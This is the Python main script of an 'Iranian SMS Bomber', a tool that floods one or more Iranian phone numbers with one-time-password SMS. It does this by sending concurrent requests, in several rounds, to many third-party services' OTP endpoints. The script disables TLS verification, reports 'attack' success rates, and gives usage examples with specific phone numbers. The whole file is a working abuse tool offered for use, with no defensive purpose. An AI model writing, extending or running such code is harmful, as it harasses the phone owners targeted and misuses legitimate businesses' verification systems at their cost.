# main.py - Iranian SMS Bomber (CLEANED - 100% success rate services only)
# Usage examples:
#   python main.py 9125531546
#   python main.py 9125531546 9131234567 9171111111
#   python main.py 9125531546 9131234567 --rounds 3 --threads 20 --timeout 4


import sys
import time
import random
import argparse
from concurrent.futures import ThreadPoolExecutor, as_completed


from requests import post, get, RequestException


from api import get_services



def normalize_number(raw):
    """Convert any Iranian phone format to bare 10-digit number."""
    raw = raw.strip().lstrip("+")
    if raw.startswith("0098"):
        raw = raw[4:]
    elif raw.startswith("98"):
        raw = raw[2:]
    elif raw.startswith("0"):
        raw = raw[1:]
    # Remove any remaining non-digit characters
    raw = "".join(ch for ch in raw if ch.isdigit())
    if len(raw) != 10:
        raise ValueError(f"Invalid Iranian number (expected 10 digits, got {len(raw)}): {raw}")
    return raw



def send_one(name, method, url, data, headers, data_type, timeout):
    """Execute a single API call and return (name, success, status_or_error)."""
    try:
        if data_type == "json":
            # Handle headers that may contain extra params key
            req_headers = {k: v for k, v in headers.items() if k != "params"}
            extra_params = headers.get("params", {})
            if data is None:
                resp = post(url, headers=req_headers, params=extra_params, timeout=timeout, verify=False)
            else:
                resp = post(url, json=data, headers=req_headers, params=extra_params, timeout=timeout, verify=False)
        elif data_type == "data":
            resp = post(url, data=data, headers=headers, timeout=timeout, verify=False)
        elif data_type == "get_params":
            resp = get(url, params=data, headers=headers, timeout=timeout, verify=False)
        elif data_type == "get_url":
            resp = get(url, headers=headers, timeout=timeout, verify=False)
        else:
            return (name, False, "unknown_data_type")


        if resp.status_code in (200, 201, 202, 204):
            return (name, True, resp.status_code)
        elif resp.status_code in (302, 303, 307, 308):
            return (name, True, resp.status_code)
        elif resp.status_code == 429:
            return (name, False, f"429 (rate limited)")
        else:
            return (name, False, resp.status_code)


    except RequestException as e:
        return (name, False, str(e)[:60])
    except Exception as e:
        return (name, False, str(e)[:60])



def attack_single_number(number, rounds, thread_count, timeout, delay_between_services=0.05):
    """
    Send OTP requests to a single number for the specified number of rounds.
    Returns aggregate stats.
    """
    n = normalize_number(number)
    print(f"\n{'='*60}")
    print(f"Target: 0{n}  |  Rounds: {rounds}  |  Threads: {thread_count}  |  Timeout: {timeout}s")
    print(f"{'='*60}")


    total_sent = 0
    total_success = 0
    total_failed = 0


    # Build the service list once per number
    svc_list = get_services(n)
    random.shuffle(svc_list)


    for rnd in range(1, rounds + 1):
        print(f"\n--- Round {rnd}/{rounds} ---")
        round_sent = 0
        round_success = 0
        round_failed = 0
        start_time = time.time()


        # Shuffle services each round for variety
        random.shuffle(svc_list)


        with ThreadPoolExecutor(max_workers=thread_count) as executor:
            futures = {}
            for svc in svc_list:
                name, method, url, data, headers, data_type = svc
                future = executor.submit(send_one, name, method, url, data, headers, data_type, timeout)
                futures[future] = name
                time.sleep(delay_between_services)


            for future in as_completed(futures):
                name, success, status = future.result()
                round_sent += 1
                if success:
                    round_success += 1
                else:
                    round_failed += 1


                status_char = "+" if success else "-"
                print(f"  [{status_char}] {name}: {status}")
                sys.stdout.flush()


        elapsed = time.time() - start_time
        total_sent += round_sent
        total_success += round_success
        total_failed += round_failed


        print(f"  Round {rnd} done: {round_success} success / {round_failed} failed in {elapsed:.1f}s")


        if rnd < rounds:
            wait_time = random.uniform(1, 2)
            print(f"  Waiting {wait_time:.1f}s before next round...")
            time.sleep(wait_time)


    print(f"\n{'─'*40}")
    print(f"Number 0{n} complete:")
    print(f"  Total sent:   {total_sent}")
    print(f"  Successful:   {total_success}")
    print(f"  Failed:       {total_failed}")
    if total_sent:
        print(f"  Success rate: {total_success/total_sent*100:.1f}%")
    print(f"{'─'*40}")


    return {"number": f"0{n}", "sent": total_sent, "success": total_success, "failed": total_failed}



def main():
    parser = argparse.ArgumentParser(
        description="Iranian SMS Bomber - Send OTP to Iranian phone numbers",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python main.py 9125531546
  python main.py 9125531546 9131234567 9171111111
  python main.py 9125531546 9131234567 --rounds 3 --threads 20 --timeout 4
        """
    )
    parser.add_argument("numbers", nargs="+", help="One or more Iranian phone numbers (any format: 0912..., +98..., 912...)")
    parser.add_argument("--rounds", type=int, default=1, help="Number of attack rounds per number (default: 1)")
    parser.add_argument("--threads", type=int, default=10, help="Concurrent threads (default: 10)")
    parser.add_argument("--timeout", type=int, default=5, help="Request timeout in seconds (default: 5)")
    parser.add_argument("--delay", type=float, default=0.05, help="Delay between service submissions (default: 0.05)")
    parser.add_argument("--pause", type=float, default=1.0, help="Pause between different numbers in seconds (default: 1.0)")


    args = parser.parse_args()


    num_rounds = max(1, args.rounds)
    num_threads = max(1, min(100, args.threads))
    req_timeout = max(1, min(30, args.timeout))


    results_summary = []


    print(f"\n{'='*60}")
    print(f"TARGETING {len(args.numbers)} NUMBER(S)")
    print(f"Rounds per number: {num_rounds} | Threads: {num_threads} | Timeout: {req_timeout}s")
    print(f"{'='*60}")


    for idx, raw_number in enumerate(args.numbers, 1):
        print(f"\n>>> Processing number {idx}/{len(args.numbers)}: {raw_number}")
        try:
            result = attack_single_number(raw_number, num_rounds, num_threads, req_timeout, args.delay)
            results_summary.append(result)


            # Pause between different numbers
            if idx < len(args.numbers):
                pause = args.pause
                print(f"\n  Pausing {pause}s before next number...")
                time.sleep(pause)


        except ValueError as e:
            print(f"  [!] Skipping {raw_number}: {e}")
            continue


    # Final summary
    print(f"\n\n{'='*60}")
    print("FINAL SUMMARY")
    print(f"{'='*60}")
    grand_sent = 0
    grand_ok = 0
    grand_fail = 0
    for r in results_summary:
        status = f"Sent: {r['sent']}, OK: {r['success']}, Fail: {r['failed']}"
        print(f"  {r['number']:>15}  |  {status}")
        grand_sent += r["sent"]
        grand_ok += r["success"]
        grand_fail += r["failed"]
    print(f"{'─'*60}")
    print(f"  {'TOTAL':>15}  |  Sent: {grand_sent}, OK: {grand_ok}, Fail: {grand_fail}")
    if grand_sent:
        print(f"  {'':>15}  |  Success rate: {grand_ok/grand_sent*100:.1f}%")
    print(f"{'='*60}")



if __name__ == "__main__":
    main()